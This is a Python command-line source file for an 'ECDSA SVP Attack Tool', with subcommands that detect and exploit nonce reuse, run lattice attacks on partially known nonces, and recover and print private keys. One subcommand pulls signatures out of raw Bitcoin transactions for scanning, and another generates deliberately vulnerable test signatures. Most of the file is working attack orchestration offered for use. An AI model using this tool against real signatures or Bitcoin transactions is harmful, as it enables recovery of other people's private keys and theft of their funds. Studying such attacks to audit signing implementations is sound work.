#!/usr/bin/env python3
"""
ECDSA SVP Attack Tool - Main CLI Interface

Command-line interface for demonstrating lattice-based attacks
on weak ECDSA signatures.
"""

import sys
import json
import argparse
from typing import List, Optional

from ecdsa_svp_attack.core import ECDSA, secp256k1
from ecdsa_svp_attack.core.ecdsa import ECDSASignature
from ecdsa_svp_attack.attacks import NonceReuseAttack, LatticeAttack
from ecdsa_svp_attack.utils import BitcoinSignatureParser


def load_signatures_from_file(filepath: str) -> List[ECDSASignature]:
    """Load signatures from JSON file"""
    with open(filepath, 'r') as f:
        data = json.load(f)

    signatures = []
    for sig_data in data['signatures']:
        sig = ECDSASignature(
            r=int(sig_data['r'], 16),
            s=int(sig_data['s'], 16),
            message_hash=int(sig_data['message_hash'], 16)
        )
        signatures.append(sig)

    return signatures


def save_signatures_to_file(signatures: List[ECDSASignature], filepath: str):
    """Save signatures to JSON file"""
    data = {
        'curve': 'secp256k1',
        'signatures': [
            {
                'r': hex(sig.r),
                's': hex(sig.s),
                'message_hash': hex(sig.message_hash)
            }
            for sig in signatures
        ]
    }

    with open(filepath, 'w') as f:
        json.dump(data, f, indent=2)


def cmd_detect_reuse(args):
    """Detect nonce reuse in signatures"""
    print("=" * 70)
    print("ECDSA Nonce Reuse Detection")
    print("=" * 70)

    # Load signatures
    signatures = load_signatures_from_file(args.signatures)
    print(f"\nLoaded {len(signatures)} signatures from {args.signatures}")

    # Analyze for nonce reuse
    attack = NonceReuseAttack()
    analysis = attack.analyze_signatures(signatures)

    # Print report
    print("\n" + attack.format_report(analysis))

    # Save results if requested
    if args.output and analysis.get('private_key'):
        results = {
            'vulnerable': analysis['vulnerable'],
            'private_key': hex(analysis['private_key']),
            'verified': analysis.get('verified', False)
        }
        with open(args.output, 'w') as f:
            json.dump(results, f, indent=2)
        print(f"\nResults saved to: {args.output}")


def cmd_exploit_reuse(args):
    """Exploit nonce reuse to recover private key"""
    print("=" * 70)
    print("ECDSA Nonce Reuse Exploitation")
    print("=" * 70)

    # Parse signature 1
    r1, s1, h1 = args.sig1.split(',')
    sig1 = ECDSASignature(
        r=int(r1, 16),
        s=int(s1, 16),
        message_hash=int(h1, 16)
    )

    # Parse signature 2
    r2, s2, h2 = args.sig2.split(',')
    sig2 = ECDSASignature(
        r=int(r2, 16),
        s=int(s2, 16),
        message_hash=int(h2, 16)
    )

    print(f"\nSignature 1: r={hex(sig1.r)[:20]}..., s={hex(sig1.s)[:20]}...")
    print(f"Signature 2: r={hex(sig2.r)[:20]}..., s={hex(sig2.s)[:20]}...")

    # Check for nonce reuse
    if sig1.r != sig2.r:
        print("\n[ERROR] Signatures do not have the same r value (no nonce reuse)")
        print("        Cannot exploit these signatures")
        sys.exit(1)

    print("\n[OK] Nonce reuse detected (r values match)")

    # Exploit
    attack = NonceReuseAttack()
    private_key = attack.exploit(sig1, sig2)

    if private_key:
        print("\n" + "=" * 70)
        print("SUCCESS: Private key recovered!")
        print("=" * 70)
        print(f"\nPrivate key: {hex(private_key)}")
        print(f"Private key (decimal): {private_key}")

        # Verify by computing public key
        ecdsa = ECDSA()
        public_key = private_key * ecdsa.G
        print(f"\nPublic key: {public_key.to_bytes(compressed=True).hex()}")

        if args.output:
            with open(args.output, 'w') as f:
                json.dump({
                    'private_key': hex(private_key),
                    'public_key': public_key.to_bytes(compressed=True).hex()
                }, f, indent=2)
            print(f"\nResults saved to: {args.output}")
    else:
        print("\n[ERROR] Failed to recover private key")
        sys.exit(1)


def cmd_lattice_attack(args):
    """Perform lattice attack with partial nonce knowledge"""
    print("=" * 70)
    print("ECDSA Lattice Attack (Partial Nonce)")
    print("=" * 70)

    # Load signatures
    signatures = load_signatures_from_file(args.signatures)
    print(f"\nLoaded {len(signatures)} signatures from {args.signatures}")
    print(f"Known bits: {args.known_bits}")
    print(f"Known position: {args.known_position}")

    # Estimate complexity
    attack = LatticeAttack()
    complexity = attack.estimate_attack_complexity(len(signatures), args.known_bits)

    print("\n" + "-" * 70)
    print("Attack Complexity Estimate:")
    print("-" * 70)
    for key, value in complexity.items():
        print(f"  {key}: {value}")

    if not complexity['feasible']:
        print("\n[WARNING] Attack may not be feasible with current parameters")
        print(f"          Need at least {complexity['required_signatures']} signatures")

        if not args.force:
            print("\nUse --force to attempt anyway")
            return

    # Perform attack
    print("\n" + "-" * 70)
    print("Performing lattice attack...")
    print("-" * 70)

    private_key = attack.attack_partial_nonce(signatures, args.known_bits)

    if private_key:
        print("\n" + "=" * 70)
        print("SUCCESS: Private key recovered!")
        print("=" * 70)
        print(f"\nPrivate key: {hex(private_key)}")

        if args.output:
            with open(args.output, 'w') as f:
                json.dump({'private_key': hex(private_key)}, f, indent=2)
            print(f"\nResults saved to: {args.output}")
    else:
        print("\n[FAILED] Could not recover private key")
        print("         Try with more signatures or different parameters")


def cmd_analyze_bitcoin(args):
    """Analyze Bitcoin transactions for weak signatures"""
    print("=" * 70)
    print("Bitcoin Transaction Signature Analysis")
    print("=" * 70)

    parser = BitcoinSignatureParser()

    if args.txhex:
        # Analyze single transaction hex
        print(f"\nAnalyzing transaction: {args.txhex[:40]}...")
        signatures = parser.extract_signatures_from_input(args.txhex)
    elif args.address:
        # Would need Bitcoin RPC connection to fetch transactions
        print(f"\nAnalyzing address: {args.address}")
        print("[INFO] Bitcoin RPC integration not yet implemented")
        print("       Use --txhex to analyze raw transaction hex instead")
        return
    else:
        print("[ERROR] Must provide either --txhex or --address")
        sys.exit(1)

    print(f"\nFound {len(signatures)} signatures")

    if not signatures:
        print("No signatures found in transaction")
        return

    # Analyze for vulnerabilities
    attack = NonceReuseAttack()
    analysis = attack.analyze_signatures(signatures)

    print("\n" + attack.format_report(analysis))

    if args.output:
        save_signatures_to_file(signatures, args.output)
        print(f"\nSignatures saved to: {args.output}")


def cmd_generate_vulnerable(args):
    """Generate example vulnerable signatures for testing"""
    print("=" * 70)
    print("Generate Vulnerable Signatures (For Testing)")
    print("=" * 70)

    ecdsa = ECDSA()

    # Generate a keypair
    private_key, public_key = ecdsa.generate_keypair()

    print(f"\nGenerated private key: {hex(private_key)[:40]}...")
    print(f"Public key: {public_key.to_bytes(compressed=True).hex()}")

    # Generate signatures with reused nonce
    import secrets
    k_reused = secrets.randbelow(ecdsa.curve.n - 1) + 1

    print(f"\nGenerating {args.count} signatures ({args.count - 1} with reused nonce)...")

    signatures = []
    for i in range(args.count):
        message = f"Transaction {i}".encode()

        if i == 0:
            # First signature uses secure nonce
            sig = ecdsa.sign(private_key, message, rfc6979=True)
        else:
            # Remaining signatures reuse the same nonce (vulnerable!)
            sig = ecdsa.sign(private_key, message, k=k_reused, rfc6979=False)

        signatures.append(sig)

    print(f"Generated {len(signatures)} signatures")

    # Save to file
    output_file = args.output or "examples/vulnerable_sigs.json"

    data = {
        'curve': 'secp256k1',
        'private_key': hex(private_key),
        'public_key': public_key.to_bytes(compressed=True).hex(),
        'vulnerability': 'nonce_reuse',
        'reused_nonce': hex(k_reused),
        'signatures': [
            {
                'r': hex(sig.r),
                's': hex(sig.s),
                'message_hash': hex(sig.message_hash),
                'message': f"Transaction {i}"
            }
            for i, sig in enumerate(signatures)
        ]
    }

    import os
    os.makedirs(os.path.dirname(output_file), exist_ok=True)

    with open(output_file, 'w') as f:
        json.dump(data, f, indent=2)

    print(f"\nVulnerable signatures saved to: {output_file}")
    print("\n[WARNING] These signatures are intentionally vulnerable!")
    print("          Use only for educational and testing purposes")


def main():
    """Main CLI entry point"""
    parser = argparse.ArgumentParser(
        description='ECDSA SVP Attack Tool - Lattice-based attacks on weak ECDSA signatures',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Detect nonce reuse in signatures
  %(prog)s detect-reuse --signatures sigs.json

  # Exploit nonce reuse to recover private key
  %(prog)s exploit-reuse --sig1 <r1,s1,h1> --sig2 <r2,s2,h2>

  # Lattice attack with partial nonce knowledge
  %(prog)s lattice-attack --signatures sigs.json --known-bits 8

  # Analyze Bitcoin transaction
  %(prog)s analyze-bitcoin --txhex <transaction_hex>

  # Generate vulnerable test signatures
  %(prog)s generate-vulnerable --count 5 --output test_sigs.json

For more information, see README.md
        """
    )

    subparsers = parser.add_subparsers(dest='command', help='Command to execute')

    # detect-reuse command
    p_detect = subparsers.add_parser('detect-reuse', help='Detect nonce reuse in signatures')
    p_detect.add_argument('--signatures', required=True, help='JSON file containing signatures')
    p_detect.add_argument('--output', help='Output file for results')
    p_detect.set_defaults(func=cmd_detect_reuse)

    # exploit-reuse command
    p_exploit = subparsers.add_parser('exploit-reuse', help='Exploit nonce reuse to recover private key')
    p_exploit.add_argument('--sig1', required=True, help='First signature (r,s,h in hex)')
    p_exploit.add_argument('--sig2', required=True, help='Second signature (r,s,h in hex)')
    p_exploit.add_argument('--output', help='Output file for results')
    p_exploit.set_defaults(func=cmd_exploit_reuse)

    # lattice-attack command
    p_lattice = subparsers.add_parser('lattice-attack', help='Lattice attack with partial nonce knowledge')
    p_lattice.add_argument('--signatures', required=True, help='JSON file containing signatures')
    p_lattice.add_argument('--known-bits', type=int, default=8, help='Number of known nonce bits')
    p_lattice.add_argument('--known-position', choices=['msb', 'lsb'], default='msb', help='Position of known bits')
    p_lattice.add_argument('--force', action='store_true', help='Force attack even if not feasible')
    p_lattice.add_argument('--output', help='Output file for results')
    p_lattice.set_defaults(func=cmd_lattice_attack)

    # analyze-bitcoin command
    p_bitcoin = subparsers.add_parser('analyze-bitcoin', help='Analyze Bitcoin transactions')
    p_bitcoin.add_argument('--address', help='Bitcoin address to analyze')
    p_bitcoin.add_argument('--txhex', help='Raw transaction hex')
    p_bitcoin.add_argument('--output', help='Output file for extracted signatures')
    p_bitcoin.set_defaults(func=cmd_analyze_bitcoin)

    # generate-vulnerable command
    p_gen = subparsers.add_parser('generate-vulnerable', help='Generate vulnerable test signatures')
    p_gen.add_argument('--count', type=int, default=5, help='Number of signatures to generate')
    p_gen.add_argument('--output', help='Output file (default: examples/vulnerable_sigs.json)')
    p_gen.set_defaults(func=cmd_generate_vulnerable)

    # Parse arguments
    args = parser.parse_args()

    if not args.command:
        parser.print_help()
        sys.exit(1)

    # Execute command
    try:
        args.func(args)
    except KeyboardInterrupt:
        print("\n\n[Interrupted by user]")
        sys.exit(130)
    except Exception as e:
        print(f"\n[ERROR] {e}")
        import traceback
        traceback.print_exc()
        sys.exit(1)


if __name__ == '__main__':
    main()
